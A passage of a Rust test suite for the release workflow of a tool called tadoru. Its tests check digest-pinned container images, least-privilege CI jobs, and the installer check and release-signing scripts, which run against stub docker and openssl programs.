    assert!(jobs.len() >= 6, "ci.yml has {} jobs", jobs.len());
    for (name, job) in &jobs {
        let runs: Vec<&str> = job
            .lines()
            .filter(|line| line.trim_start().starts_with("runs-on:"))
            .collect();
        assert_eq!(runs, [routing], "{name} runs a pull request elsewhere");
        assert!(
            !job.contains("permissions:"),
            "{name} asks for a permission"
        );
    }
    let on: Vec<&str> = ci
        .lines()
        .skip_while(|line| *line != "on:")
        .skip(1)
        .take_while(|line| line.starts_with(' ') || line.is_empty())
        .filter(|line| line.starts_with("  ") && !line.starts_with("   "))
        .map(str::trim)
        .collect();
    assert_eq!(
        on,
        ["push:", "pull_request:", "workflow_dispatch:"],
        "ci.yml starts on another event"
    );
}

/// True where `digest` is the digest of an image as Docker names it: 64 lower-case hexadecimal
/// digits.
fn is_digest(digest: &str) -> bool {
    digest.len() == 64
        && digest
            .bytes()
            .all(|byte| byte.is_ascii_hexdigit() && !byte.is_ascii_uppercase())
}

/// glibc 2.31 is the Debian 11 of one index digest, so only a commit moves it. `oldest-libc` and the
/// table of `installer` name the same one.
#[test]
fn the_oldest_libc_is_pinned_by_digest() {
    let workflow = release_workflow();
    let mut digests: Vec<&str> = workflow
        .match_indices("debian:bullseye")
        .map(|(at, name)| {
            workflow[at + name.len()..]
                .split_whitespace()
                .next()
                .and_then(|rest| rest.strip_prefix("@sha256:"))
                .expect("Debian 11 is named by its digest")
        })
        .collect();
    assert_eq!(digests.len(), 2, "release.yml names Debian 11 twice");
    digests.dedup();
    assert_eq!(digests.len(), 1, "the two jobs run another Debian 11");
    assert!(
        is_digest(digests[0]),
        "the digest of Debian 11 is not 64 lower-case hexadecimal digits"
    );
}

/// The job `installer` of release.yml, as its text.
fn installer_job() -> String {
    test_jobs()
        .into_iter()
        .find(|(name, _)| name == "installer")
        .map(|(_, job)| job)
        .expect("release.yml has a job installer")
}

/// The table of `installer` names each system that the script meets, by the digest of its image, and
/// its rows run on the runner of their machine. Debian 12 is the same index on both machines.
#[test]
fn the_installer_job_names_each_system_by_digest() {
    let job = installer_job();
    let table = &job[job.find("      IMAGES: |\n").expect("a table of images")..];
    let mut rows = Vec::new();
    let mut digests = std::collections::BTreeMap::new();
    for line in table
        .lines()
        .skip(1)
        .take_while(|line| line.starts_with("        "))
    {
        let fields: Vec<&str> = line.split_whitespace().collect();
        let [arch, image, expect, lacks] = fields[..] else {
            panic!("a row has not four fields: {line}");
        };
        let (tag, digest) = image.split_once("@sha256:").expect("an image by digest");
        assert!(is_digest(digest), "{tag} has no digest");
        assert_eq!(
            *digests.entry(tag).or_insert(digest),
            digest,
            "{tag} is two images"
        );
        rows.push(format!("{arch} {tag} {expect} {lacks}"));
    }
    assert_eq!(
        rows,
        [
            "amd64 debian:bullseye glibc-2.31 systemctl",
            "amd64 debian:bookworm glibc-2.36 systemctl",
            "amd64 debian:trixie glibc-2.41 systemctl",
            "amd64 ubuntu:20.04 glibc-2.31 systemctl",
            "amd64 ubuntu:24.04 glibc-2.39 systemctl",
            "amd64 fedora:45 glibc-2.44 systemctl,dpkg-query",
            "amd64 alpine:3.25 musl useradd,systemctl,dpkg-query",
            "arm64 debian:bookworm glibc-2.36 systemctl",
        ]
    );
}

/// `installer` runs the rows without emulation first. Then the amd64 runner gets the emulator of
/// 32-bit arm from the archive of Ubuntu, also after a failed row, and makes sure that the kernel
/// holds it. The job runs no privileged container and no other action, and it names no token.
#[test]
fn the_installer_job_runs_every_row_with_no_more_rights() {
    let job = installer_job();
    let steps = steps(&job);
    let uses: Vec<&str> = steps
        .iter()
        .flat_map(|step| step.lines())
        .filter_map(|line| line.trim().strip_prefix("uses: "))
        .map(|action| action.split('@').next().unwrap_or_default())
        .collect();
    assert_eq!(uses, ["actions/checkout", "actions/download-artifact"]);
    for word in [
        "secrets.",
        "github.token",
        "GH_TOKEN",
        "--privileged",
        "docker run",
        "docker login",
        "gh release",
        "continue-on-error",
    ] {
        assert!(
            !steps.iter().any(|step| step.contains(word)),
            "installer has `{word}`"
        );
    }
    let step = |name: &str| {
        steps
            .iter()
            .position(|step| step.starts_with(&format!("name: {name}\n")))
            .unwrap_or_else(|| panic!("installer has no step '{name}'"))
    };
    let check = step("Check each image");
    let emulated = step("Check a system of 32-bit arm under emulation");
    assert!(check < emulated, "the emulator comes before the other rows");
    assert_eq!(emulated, steps.len() - 1, "a step follows the last row");
    for (at, step) in steps.iter().enumerate() {
        assert_eq!(step.contains("qemu"), at == emulated, "step {at}: {step}");
        assert_eq!(step.contains("\n        if: "), at == emulated, "{step}");
    }
    let lines: Vec<&str> = steps[emulated].lines().map(str::trim).collect();
    for line in [
        "if: ${{ !cancelled() && matrix.arch == 'amd64' }}",
        "set -euo pipefail",
        "sudo apt-get install -y --no-install-recommends qemu-user-static",
        "sudo systemctl restart systemd-binfmt",
        "grep -qE '^flags: [A-Z]*F' /proc/sys/fs/binfmt_misc/qemu-arm || {",
        "\"$ARM_IMAGE\" 32-bit systemctl || {",
    ] {
        assert!(lines.contains(&line), "the emulated row lacks `{line}`");
    }
    assert_eq!(
        lines.iter().filter(|line| **line == "exit 1").count(),
        2,
        "the emulated row passes after a failure"
    );
    let image = job
        .lines()
        .find_map(|line| {
            line.trim()
                .strip_prefix("ARM_IMAGE: arm32v7/debian:bookworm@sha256:")
        })
        .expect("the image of 32-bit arm by digest");
    assert!(is_digest(image), "the image of 32-bit arm has no digest");
}

/// The lines of `text` after the line that ends with `start`, up to the first line with a smaller
/// indent, without that indent.
fn literal(text: &str, start: &str, indent: usize) -> String {
    let at = text
        .find(start)
        .unwrap_or_else(|| panic!("no `{start}` in the text"));
    let margin = " ".repeat(indent);
    text[at + start.len()..]
        .lines()
        .map_while(|line| line.strip_prefix(&margin))
        .map(|line| format!("{line}\n"))
        .collect()
}

/// The step "Check each image", run by bash with a check that reads its standard input and fails for
/// one row in the middle: each row of the runner has its call, and the step fails. A runner without
/// a row fails too.
#[cfg(unix)]
#[test]
fn a_failed_row_of_the_installer_job_stops_no_other_row() {
    use std::os::unix::fs::PermissionsExt;
    let job = installer_job();
    let images = literal(&job, "IMAGES: |\n", 8);
    let step = &job[job.find("- name: Check each image\n").expect("the step")..];
    let text = literal(step, "run: |\n", 10);
    // This test runs the text on the machine of the developer.
    for word in ["sudo", "docker", "apt"] {
        assert!(
            !text.contains(word),
            "the step has `{word}`, so it does not run here"
        );
    }
    let run = |arch: &str, fails: &str| {
        let dir = tempfile::tempdir().expect("a temporary directory");
        let scripts = dir.path().join("packaging/release");
        std::fs::create_dir_all(&scripts).expect("a directory of scripts");
        let check = scripts.join("check-installer.sh");
        std::fs::write(
            &check,
            "#!/bin/sh\ncat >/dev/null\necho \"$*\" >>calls\ncase \"$5\" in \"$FAILS\"@*) exit 1 ;; esac\n",
        )
        .expect("a check");
        std::fs::set_permissions(&check, std::fs::Permissions::from_mode(0o755))
            .expect("an executable check");
        let done = std::process::Command::new("bash")
            .args(["-c", &text])
            .current_dir(dir.path())
            .env("RUNNER_TEMP", "/runner")
            .env("VERSION", "1.2.3")
            .env("ARCH", arch)
            .env("IMAGES", &images)
            .env("FAILS", fails)
            .output()
            .expect("bash runs");
        let calls = std::fs::read_to_string(dir.path().join("calls")).unwrap_or_default();
        (
            done.status.code(),
            String::from_utf8_lossy(&done.stdout).into_owned(),
            calls.lines().map(str::to_owned).collect::<Vec<_>>(),
        )
    };
    let expected = |arch: &str| -> Vec<String> {
        images
            .lines()
            .filter_map(|row| row.strip_prefix(&format!("{arch} ")))
            .map(|row| format!("/runner/release-signed/release /runner/release-signed/tadoru-install.sh 1.2.3 {arch} {row}"))
            .collect()
    };
    assert_eq!(expected("amd64").len(), 7);
    assert_eq!(expected("arm64").len(), 1);
    for arch in ["amd64", "arm64"] {
        let (code, out, calls) = run(arch, "none");
        assert_eq!((code, calls), (Some(0), expected(arch)), "{arch}: {out}");
    }
    let (code, out, calls) = run("amd64", "ubuntu:20.04");
    assert_eq!((code, calls), (Some(1), expected("amd64")), "{out}");
    let errors: Vec<&str> = out.lines().filter(|l| l.starts_with("::error::")).collect();
    assert_eq!(errors.len(), 1, "{out}");
    assert!(
        errors[0].starts_with("::error::the check of ubuntu:20.04@sha256:")
            && errors[0].ends_with(" failed, see the line above"),
        "{out}"
    );
    let (code, out, calls) = run("riscv64", "none");
    assert_eq!((code, calls.len()), (Some(1), 0), "{out}");
    assert!(out.contains("the table has no row for riscv64"), "{out}");
}

/// `packaging/release/check-installer.sh` against a `docker` that answers from files, so each rule of
/// the check meets an image that breaks it.
#[cfg(unix)]
mod check_installer {
    use super::*;
    use std::os::unix::fs::PermissionsExt;

    /// The openssl of an image, which answers the question of the check itself.
    #[derive(Clone, Copy, Debug)]
    enum Openssl {
        New,
        /// One before 3.0.
        Old,
        /// The program is there and does not start.
        Broken,
        Missing,
    }

    impl Openssl {
        /// What `openssl pkeyutl -help` prints, with lines of the real help.
        fn help(self) -> Option<&'static str> {
            match self {
                Self::New => Some(
                    "Usage: pkeyutl [options]\n -rawin              Indicate the input data is in raw form\n -sigfile infile     Signature file (verify operation only)",
                ),
                Self::Old => Some(
                    "Usage: pkeyutl [options]\n -sigfile infile     Signature file (verify operation only)",
                ),
                Self::Broken => Some(
                    "openssl: error while loading shared libraries: libssl.so.3: cannot open shared object file: No such file or directory",
                ),
                Self::Missing => None,
            }
        }
    }

    /// What the two runs of the script in an image answer, and the tools that the image lacks.
    #[derive(Clone)]
    struct Image {
        expect: &'static str,
        lacks: &'static str,
        missing: String,
        /// Standard output, standard error and the exit code, with `--check-only` and without.
        runs: [(String, String, u8); 2],
        /// The openssl of the image.
        openssl: Openssl,
        /// How many pulls fail before one passes.
        failed_pulls: u32,
    }

    const NAME: &str =
        "system:1@sha256:0000000000000000000000000000000000000000000000000000000000000000";
    const SYSTEMD: &str = "tadoru-install: systemd does not run as the init system here: /run/systemd/system is not a directory.\ntadoru-install: next.\n";
    const SYSTEMCTL: &str = "tadoru-install: a tool of the install is missing: systemctl (systemd).\ntadoru-install: next.\n";
    const WARNING: &str =
        "tadoru-install: warning: the directory /payload of --from belongs to uid 1001.\n";
    /// The lines of a run that passed every check of the fetch, after the three that a run without
    /// `--check-only` prints too.
    const PASSED: [&str; 10] = [
        "user: root, so no sudo",
        "disk: enough room",
        "paths: owned by root",
        "existing install: none",
        "version: 1.2.3",
        "signature: the release key signed SHA256SUMS",
        "SHA256SUMS: one line names tadoru-1.2.3-linux-amd64.tar.gz",
        "checksum: tadoru-1.2.3-linux-amd64.tar.gz matches SHA256SUMS",
        "archive: the four files of a release",
        "binary: tadoru 1.2.3 (abc) runs on this machine",
    ];

    fn out(lines: &[&str]) -> String {
        lines
            .iter()
            .map(|line| format!("tadoru-install: {line}\n"))
            .collect()
    }

    fn glibc() -> Image {
        let start = [
            "system: Linux",
            "architecture: x86_64 (linux-amd64)",
            "C library: glibc 2.36",
        ];
        let mut all = start.to_vec();
        all.extend(PASSED);
        all.push("check only: tadoru 1.2.3, from tadoru-1.2.3-linux-amd64.tar.gz");
        Image {
            expect: "glibc-2.36",
            lacks: "systemctl",
            missing: "systemctl,".to_owned(),
            runs: [
                (out(&all), format!("{SYSTEMD}{SYSTEMCTL}{WARNING}"), 1),
                (out(&start), SYSTEMD.to_owned(), 1),
            ],
            openssl: Openssl::New,
            failed_pulls: 0,
        }
    }

    fn stopped(expect: &'static str, lines: &[&str], stop: &str) -> Image {
        let run = (
            out(lines),
            format!("tadoru-install: {stop}\ntadoru-install: next.\n"),
            1,
        );
        Image {
            expect,
            lacks: "-",
            missing: String::new(),
            runs: [run.clone(), run],
            openssl: Openssl::New,
            failed_pulls: 0,
        }
    }

    fn musl() -> Image {
        stopped(
            "musl",
            &["system: Linux", "architecture: x86_64 (linux-amd64)"],
            "getconf has no GNU_LIBC_VERSION, so this system does not run glibc. musl.",
        )
    }

    fn arm() -> Image {
        stopped(
            "32-bit",
            &["system: Linux"],
            "this machine is armv7l, and the release is for x86_64 and aarch64 only.",
        )
    }

    /// The exit code of the check, its standard error, and the calls of `docker`.
    fn check(image: &Image, name: &str) -> (Option<i32>, String, Vec<String>) {
        let dir = tempfile::tempdir().expect("a temporary directory");
        let bin = dir.path().join("bin");
        std::fs::create_dir(&bin).expect("a directory of programs");
        for (program, body) in [
            ("timeout", "shift\nexec \"$@\"\n"),
            ("sleep", ""),
            (
                "docker",
                r#"printf '%s ' "$@" | tr '\n' ' ' >>"$ANSWERS/calls"
echo >>"$ANSWERS/calls"
if [ "$1" = pull ]; then
	[ "$(wc -l <"$ANSWERS/calls")" -gt "$(cat "$ANSWERS/failed_pulls")" ]
	exit
fi
case "$*" in
*'pkeyutl -help'*)
    for text; do :; done
    exec env PATH="$ANSWERS/image-bin" /bin/sh -c "$text" ;;
*'command -v'*) cat "$ANSWERS/missing"; exit 0 ;;
*--check-only*) run=0 ;;
*) run=1 ;;
esac
cat "$ANSWERS/$run.out"
cat "$ANSWERS/$run.err" >&2
exit "$(cat "$ANSWERS/$run.code")"
"#,
            ),
        ] {
            let path = bin.join(program);
            std::fs::write(&path, format!("#!/bin/sh\n{body}")).expect("a program");
            std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755))
                .expect("an executable program");
        }
        let put = |name: String, text: &str| {
            std::fs::write(dir.path().join(name), text).expect("an answer");
        };
        put("missing".to_owned(), &image.missing);
        let own = dir.path().join("image-bin");
        std::fs::create_dir(&own).expect("the programs of the image");
        if let Some(help) = image.openssl.help() {
            let text = format!(
                "#!/bin/sh\n[ \"$*\" = 'pkeyutl -help' ] || exit 9\necho '{help}' >&2\nexit 1\n"
            );
            let program = own.join("openssl");
            std::fs::write(&program, text).expect("an openssl");
            std::fs::set_permissions(&program, std::fs::Permissions::from_mode(0o755))
                .expect("its mode");
        }
        put("failed_pulls".to_owned(), &image.failed_pulls.to_string());
        for (run, (out, err, code)) in image.runs.iter().enumerate() {
            put(format!("{run}.out"), out);
            put(format!("{run}.err"), err);
            put(format!("{run}.code"), &code.to_string());
        }
        let path = std::env::var("PATH").expect("a PATH");
        let done = std::process::Command::new("sh")
            .arg(root().join("packaging/release/check-installer.sh"))
            .args([
                "/a payload",
                "/a script",
                "1.2.3",
                "amd64",
                name,
                image.expect,
                image.lacks,
            ])
            .env("PATH", format!("{}:{path}", bin.display()))
            .env("ANSWERS", dir.path())
            .output()
            .expect("sh runs");
        let calls = std::fs::read_to_string(dir.path().join("calls")).unwrap_or_default();
        (
            done.status.code(),
            String::from_utf8_lossy(&done.stderr).into_owned(),
            calls.lines().map(str::to_owned).collect(),
        )
    }

    /// The check passes for each kind of row. Each container has no network, reads the payload
    /// read-only and goes at its end, and the image of 32-bit arm runs as that platform.
    #[test]
    fn it_passes_each_row_that_answers_as_expected() {
        for (image, platform) in [
            (glibc(), "linux/amd64"),
            (musl(), "linux/amd64"),
            (arm(), "linux/arm/v7"),
        ] {
            let (code, err, calls) = check(&image, NAME);
            assert_eq!(code, Some(0), "{}: {err}", image.expect);
            // Only a row that reaches the signature asks for the openssl of the image.
            let asks = usize::from(image.expect.starts_with("glibc-"));
            assert_eq!(
                calls.len(),
                4 + asks,
                "a pull, the tools, the openssl and two runs: {calls:?}"
            );
            let runs = &calls[2 + asks..];
            assert_eq!(
                calls[0].trim_end(),
                format!("pull --quiet --platform {platform} {NAME}")
            );
            let start = format!(
                "run --rm --network none --platform {platform} -v /a payload:/payload:ro -v /a script:/tadoru-install.sh:ro {NAME} sh -c "
            );
            for call in &calls[1..] {
                assert!(call.starts_with(&start), "{call}");
            }
            assert!(runs[0].contains("sh /tadoru-install.sh "), "{}", runs[0]);
            assert!(runs[0].contains("sh --from /payload --version 1.2.3 --check-only"));
            assert!(runs[1].contains("sh --from /payload --version 1.2.3 "));
            assert!(!runs[1].contains("--check-only"));
        }
    }

    /// Each state of the openssl of an image takes the one line that names it, and no other. An
    /// openssl that does not work takes none, so the row fails whatever the script says.
    #[test]
    fn a_missing_an_old_and_a_broken_openssl_are_three_states() {
        const CHECKED: &str = "signature: the release key signed SHA256SUMS";
        const MISSING: &str = "signature: not checked, because openssl is not installed";
        const OLD: &str = "signature: not checked, because the openssl of this machine has no -rawin, as OpenSSL before 3.0 and LibreSSL";
        for (openssl, takes) in [
            (Openssl::New, Some(CHECKED)),
            (Openssl::Missing, Some(MISSING)),
            (Openssl::Old, Some(OLD)),
            (Openssl::Broken, None),
        ] {
            for said in [CHECKED, MISSING, OLD] {
                let mut image = glibc();
                image.openssl = openssl;
                image.runs[0].0 = image.runs[0].0.replace(CHECKED, &format!("{said}. More"));
                let (code, err, _) = check(&image, NAME);
                let passes = takes == Some(said);
                let expected = if passes { 0 } else { 1 };
                assert_eq!(code, Some(expected), "{openssl:?} with '{said}': {err}");
                if !passes {
                    let why = takes.map_or_else(
                        || "the openssl of the image does not work".to_owned(),
                        |line| format!("no line '{line}'"),
                    );
                    assert!(err.contains(&why), "{openssl:?} with '{said}': {err}");
                }
            }
        }
    }

    /// The check fails for each answer that is not the one of the row.
    #[test]
    fn it_fails_a_row_that_answers_otherwise() {
        type Break = (&'static str, Image, &'static str, fn(&mut Image));
        let mut breaks: Vec<Break> = vec![
            (
                "one more tool is gone",
                glibc(),
                "the image lacks",
                |image| {
                    image.missing = "tar,systemctl,".to_owned();
                },
            ),
            (
                "a tool is there again",
                glibc(),
                "the image lacks '-'",
                |image| {
                    image.missing = String::new();
                },
            ),
            ("the check passes", glibc(), "exited 0", |image| {
                image.runs[0].2 = 0
            }),
            ("the install passes", glibc(), "exited 0", |image| {
                image.runs[1].2 = 0
            }),
            ("the time limit ends it", glibc(), "exited 124", |image| {
                image.runs[1].2 = 124
            }),
            (
                "another glibc",
                glibc(),
                "no line 'C library: glibc 2.31'",
                |image| {
                    image.expect = "glibc-2.31";
                },
            ),
            ("a third refusal", glibc(), "not 2 refusals", |image| {
                image.runs[0]
                    .1
                    .push_str("tadoru-install: a.\ntadoru-install: b.\n");
            }),
            ("one refusal", glibc(), "not 2 refusals", |image| {
                image.runs[0].1 = SYSTEMD.to_owned();
            }),
            (
                "another tool in the refusal",
                glibc(),
                "the refusal is",
                |image| {
                    image.runs[0].1 = format!(
                        "{SYSTEMD}{}",
                        SYSTEMCTL.replace(": systemctl", ": tar (tar), systemctl")
                    );
                },
            ),
            (
                "the install stops elsewhere",
                glibc(),
                "the refusal is",
                |image| {
                    image.runs[1].1 = SYSTEMCTL.to_owned();
                },
            ),
            ("a file stays", glibc(), "left a file", |image| {
                image.runs[0].0.push_str("left: /tmp/tadoru.x\n");
            }),
            (
                "a file of the install stays",
                glibc(),
                "left a file",
                |image| {
                    image.runs[1].0.push_str("left: /usr/bin/tadoru\n");
                },
            ),
            (
                "the install fetches",
                glibc(),
                "went on to the fetch",
                |image| {
                    image.runs[1].0.push_str("tadoru-install: version: 1.2.3\n");
                },
            ),
            (
                "a signature that is not checked",
                glibc(),
                "no line 'signature: the release key signed SHA256SUMS'",
                |image| {
                    image.runs[0].0 = image.runs[0].0.replace(
                        "signature: the release key signed SHA256SUMS",
                        "signature: not checked, because of a break",
                    );
                },
            ),
            ("musl passes for glibc", musl(), "the refusal is", |image| {
                image.expect = "32-bit";
            }),
            (
                "musl goes past the C library",
                musl(),
                "past the C library",
                |image| {
                    image.runs[0]
                        .0
                        .push_str("tadoru-install: C library: glibc 2.36\n");
                },
            ),
            (
                "32-bit arm passes the machine",
                arm(),
                "the refusal is",
                |image| {
                    image.expect = "musl";
                },
            ),
            (
                "no such expectation",
                arm(),
                "no expectation 'other'",
                |image| {
                    image.expect = "other";
                },
            ),
        ];
        for (name, image, why, change) in &mut breaks {
            change(image);
            let (code, err, _) = check(image, NAME);
            assert_eq!(code, Some(1), "{name}: {err}");
            assert!(err.contains(*why), "{name}: {err}");
        }
        for line in PASSED.into_iter().chain([
            "architecture: x86_64 (linux-amd64)",
            "check only: tadoru 1.2.3, from tadoru-1.2.3-linux-amd64.tar.gz",
        ]) {
            let mut image = glibc();
            let rest = image.runs[0].0.replace(&out(&[line]), "");
            assert_ne!(rest, image.runs[0].0, "no `{line}` to drop");
            image.runs[0].0 = rest;
            let (code, err, _) = check(&image, NAME);
            assert_eq!(code, Some(1), "without `{line}`");
            assert!(err.contains("no line '"), "without `{line}`: {err}");
        }
    }

    /// A registry that fails for a moment fails no row. One that always fails ends the check after
    /// three pulls, before any container.
    #[test]
    fn it_tries_a_pull_three_times() {
        for (failed_pulls, passes) in [(1, true), (2, true), (3, false), (9, false)] {
            let image = Image {
                failed_pulls,
                ..glibc()
            };
            let (code, err, calls) = check(&image, NAME);
            let pulls = calls
                .iter()
                .filter(|call| call.starts_with("pull "))
                .count();
            let runs = calls.iter().filter(|call| call.starts_with("run ")).count();
            if passes {
                assert_eq!(code, Some(0), "{failed_pulls}: {err}");
                assert_eq!((pulls, runs), (failed_pulls as usize + 1, 4));
            } else {
                assert_eq!(code, Some(1), "{failed_pulls}: {err}");
                assert!(err.contains("the pull failed"), "{err}");
                assert_eq!((pulls, runs), (3, 0));
            }
        }
    }

    /// An image by its tag alone is refused before anything pulls it.
    #[test]
    fn it_refuses_an_image_without_a_digest() {
        let (code, err, calls) = check(&glibc(), "debian:bookworm");
        assert_eq!(code, Some(1));
        assert!(err.contains("not named by its digest"), "{err}");
        assert!(calls.is_empty(), "{calls:?}");
    }

    /// The check reads the words of the real script. A change of a word there fails here, not at the
    /// next release.
    #[test]
    fn it_reads_the_words_of_the_install_script() {
        let script = packaged("tadoru-install.sh");
        let check = packaged("release/check-installer.sh");
        // Some lines are put together, so the script holds them in another form.
        for (read, written) in [
            (
                "systemd does not run as the init system here: ",
                "systemd does not run as the init system here: ",
            ),
            (
                "a tool of the install is missing: systemctl (systemd).",
                "\"a tool $need_what is missing:$missing.\"",
            ),
            (
                "getconf has no GNU_LIBC_VERSION, so this system does not run glibc.",
                "getconf has no GNU_LIBC_VERSION, so this system does not run glibc.",
            ),
            (
                "this machine is armv7l, and the release is for x86_64 and aarch64 only.",
                "this machine is $machine, and the release is for x86_64 and aarch64 only.",
            ),
            ("system: Linux", "say \"system: $os\""),
            ("architecture: $machine (", "say \"architecture: $machine ("),
            ("C library: glibc ", "say \"C library: "),
            ("user: root, so no sudo", "user: root, so no sudo"),
            ("disk: enough room", "disk: enough room"),
            ("paths: owned by root", "paths: owned by root"),
            ("existing install: none", "existing install: none"),
            ("version: $version", "say \"version: "),
            (
                "SHA256SUMS: one line names $archive",
                "SHA256SUMS: one line names $archive",
            ),
            ("$archive matches SHA256SUMS", "$archive matches SHA256SUMS"),
            (
                "archive: the four files of a release",
                "archive: the four files of a release",
            ),
            ("binary: tadoru $version (", "say \"binary: "),
            (
                "check only: tadoru $version, from $archive",
                "say \"check only: ",
            ),
            (": warning: ", "%s: warning: "),
        ] {
            assert!(check.contains(read), "check-installer.sh lacks `{read}`");
            assert!(
                script.contains(written),
                "tadoru-install.sh lacks `{written}`"
            );
        }
    }
}

/// `packaging/release/signed-copy.sh`, which gives the jobs `unit` and `installer` a signed release
/// before the job `sign` ran.
#[cfg(unix)]
mod signed_copy {
    use std::collections::BTreeMap;
    use std::path::{Path, PathBuf};
    use std::process::{Command, Output};

    use super::{packaged, release_workflow, root, steps, test_jobs};

    /// The public keys of TEST 1 and TEST 2 of RFC 8032, whose private halves the RFC prints.
    const RELEASE: &str = "MCowBQYDK2VwAyEA11qYAYKxCrfVS/7TyWQHOg7hcvPapiMlrwIaaPcHURo=";
    const STANDBY: &str = "MCowBQYDK2VwAyEAPUAXw+hDiVqStwqnTRt+vJyYLM8uxJaMwM1V8Sr0Zgw=";

    /// An install script with the lines of the keys, `line` as the one of the release key.
    fn script(line: &str) -> String {
        format!(
            "#!/bin/sh\ntadoru_install() {{\n{line}\n\tstandby_key=\"{STANDBY}\"\n\tunsigned_up_to=\"0.1.0\"\n\t: \"$release_key\"\n}}\ntadoru_install \"$@\"\n"
        )
    }

    fn pinned(key: &str) -> String {
        format!("\trelease_key=\"{key}\"")
    }

    /// Whether this host has an openssl that signs a file with Ed25519. CI runs Linux, where a skip
    /// would hide that nothing ran.
    fn openssl() -> bool {
        let help = Command::new("openssl").args(["pkeyutl", "-help"]).output();
        let can = help.is_ok_and(|out| {
            [out.stdout, out.stderr]
                .iter()
                .any(|text| String::from_utf8_lossy(text).contains("-rawin"))
        });
        assert!(can || !cfg!(target_os = "linux"), "no openssl with -rawin");
        if !can {
            eprintln!("skipped: no openssl with -rawin on this host");
        }
        can
    }

    /// A payload with `text` as its install script, and an empty temporary directory beside it.
    fn payload(text: &str) -> (tempfile::TempDir, PathBuf) {
        let dir = tempfile::tempdir().expect("a temporary directory");
        std::fs::create_dir(dir.path().join("tmp")).expect("tmp");
        let payload = dir.path().join("payload");
        std::fs::create_dir(&payload).expect("a payload");
        for (name, text) in [
            ("tadoru-install.sh", text),
            ("SHA256SUMS", "aaaa  tadoru-install.sh\n"),
            ("plan.json", "{\n}\n"),
        ] {
            std::fs::write(payload.join(name), text).expect("a file");
        }
        (dir, payload)
    }

    fn command(dir: &Path) -> Command {
        let mut command = Command::new("sh");
        command
            .arg(root().join("packaging/release/signed-copy.sh"))
            .args([dir.join("payload"), dir.join("signed")])
            .env("TMPDIR", dir.join("tmp"));
        command
    }

    fn run(dir: &Path) -> Output {
        command(dir).output().expect("sh runs")
    }

    /// Each file under `dir`, with its bytes.
    fn files(dir: &Path) -> BTreeMap<PathBuf, Vec<u8>> {
        let mut found = BTreeMap::new();
        for entry in std::fs::read_dir(dir).expect("a directory") {
            let path = entry.expect("an entry").path();
            if path.is_dir() {
                found.extend(files(&path));
            } else {
                found.insert(path.clone(), std::fs::read(&path).expect("a file"));
            }
        }
        found
    }

    /// Whether `openssl` takes the signature of the release in `signed` by the key of the script
    /// there, as the install script asks it.
    fn verifies(signed: &Path, key: &str) -> bool {
        let pem = signed.join("public.of.the.test");
        let text = format!("-----BEGIN PUBLIC KEY-----\n{key}\n-----END PUBLIC KEY-----\n");
        std::fs::write(&pem, text).expect("a key");
        let release = signed.join("release");
        let out = Command::new("openssl")
            .args(["pkeyutl", "-verify", "-pubin", "-rawin", "-inkey"])
            .arg(&pem)
            .arg("-in")
            .arg(release.join("SHA256SUMS"))
            .arg("-sigfile")
            .arg(release.join("SHA256SUMS.sig"))
            .output()
            .expect("openssl runs");
        std::fs::remove_file(pem).expect("the key goes");
        out.status.success()
    }

    /// The release key of the copy in `signed` of the script `text`, whose release key is `key`. The
    /// copy differs from the script in that key alone, the new key has the form of a public key, and
    /// it made the signature, which the key of the script did not.
    fn key_of_the_copy(signed: &Path, text: &str, key: &str) -> String {
        let copy = std::fs::read_to_string(signed.join("tadoru-install.sh")).expect("a copy");
        let start = copy.find("\trelease_key=\"").expect("a key") + "\trelease_key=\"".len();
        let own = copy[start..start + RELEASE.len()].to_owned();
        assert_eq!(
            copy.replacen(&own, key, 1),
            text,
            "more than the key changed"
        );
        assert!(
            own.starts_with("MCowBQYDK2VwAyEA")
                && own.ends_with('=')
                && own[..own.len() - 1]
                    .bytes()
                    .all(|byte| byte.is_ascii_alphanumeric() || b"+/".contains(&byte)),
            "the copy names no public key: {own}"
        );
        assert_ne!(own, key, "the copy names the key of the script");
        assert!(verifies(signed, &own), "the key of the copy did not sign");
        assert!(!verifies(signed, key), "the key of the script signed it");
        own
    }

    /// The copy of the script differs from the script in the release key alone, and that key made the
    /// signature. The payload keeps each byte and gets no file, so the published script is the one of
    /// the repository. The private key is nowhere after the run.
    #[test]
    fn the_copy_differs_in_the_release_key_alone_and_the_payload_in_nothing() {
        if !openssl() {
            return;
        }
        let text = script(&pinned(RELEASE));
        let mut keys = Vec::new();
        for _ in 0..2 {
            let (dir, payload) = payload(&text);
            let before = files(&payload);
            let done = run(dir.path());
            assert!(done.status.success(), "{done:?}");
            assert_eq!(files(&payload), before, "the payload changed");
            let signed = dir.path().join("signed");
            let release = files(&signed.join("release"));
            assert_eq!(release.len(), before.len() + 1);
            for (path, bytes) in &before {
                let name = path.file_name().expect("a name");
                assert_eq!(release.get(&signed.join("release").join(name)), Some(bytes));
            }
            assert_eq!(release[&signed.join("release/SHA256SUMS.sig")].len(), 64);
            let key = key_of_the_copy(&signed, &text, RELEASE);
            assert_ne!(key, STANDBY);
            assert!(files(&dir.path().join("tmp")).is_empty(), "a file stays");
            for (path, bytes) in files(dir.path()) {
                let text = String::from_utf8_lossy(&bytes);
                assert!(
                    !text.contains("PRIVATE KEY"),
                    "{} has the key",
                    path.display()
                );
            }
            for said in [&done.stdout, &done.stderr] {
                assert!(!String::from_utf8_lossy(said).contains("PRIVATE"));
            }
            keys.push(key);
        }
        assert_ne!(keys[0], keys[1], "two runs have one key");
    }

    /// A script without exactly one line of the release key in its one form is refused, before
    /// anything is made. So is a payload with a signature, one whose script or list is a link, and
    /// an output that is there.
    #[test]
    fn another_form_of_the_line_is_refused() {
        type Change = fn(&Path);
        let good = pinned(RELEASE);
        let none: Change = |_| {};
        let cases: Vec<(&str, String, Change, &str)> = vec![
            (
                "no line",
                "\t:".to_owned(),
                none,
                "does not set release_key once",
            ),
            (
                "two lines",
                format!("{good}\n{good}"),
                none,
                "does not set release_key once",
            ),
            (
                "a second value later",
                format!("{good}\n  release_key=x"),
                none,
                "does not set release_key once",
            ),
            ("the placeholder", pinned(""), none, "names no release key"),
            (
                "a short key",
                pinned(&RELEASE[..59]),
                none,
                "names no release key",
            ),
            (
                "another kind of key",
                pinned(&RELEASE.replace("MCow", "MCow0")),
                none,
                "names no release key",
            ),
            (
                "a comment behind it",
                format!("{good} # the key"),
                none,
                "names no release key",
            ),
            (
                "no indent",
                good.trim().to_owned(),
                none,
                "names no release key",
            ),
            (
                "single quotes",
                good.replace('"', "'"),
                none,
                "names no release key",
            ),
            (
                "a signature in the payload",
                good.clone(),
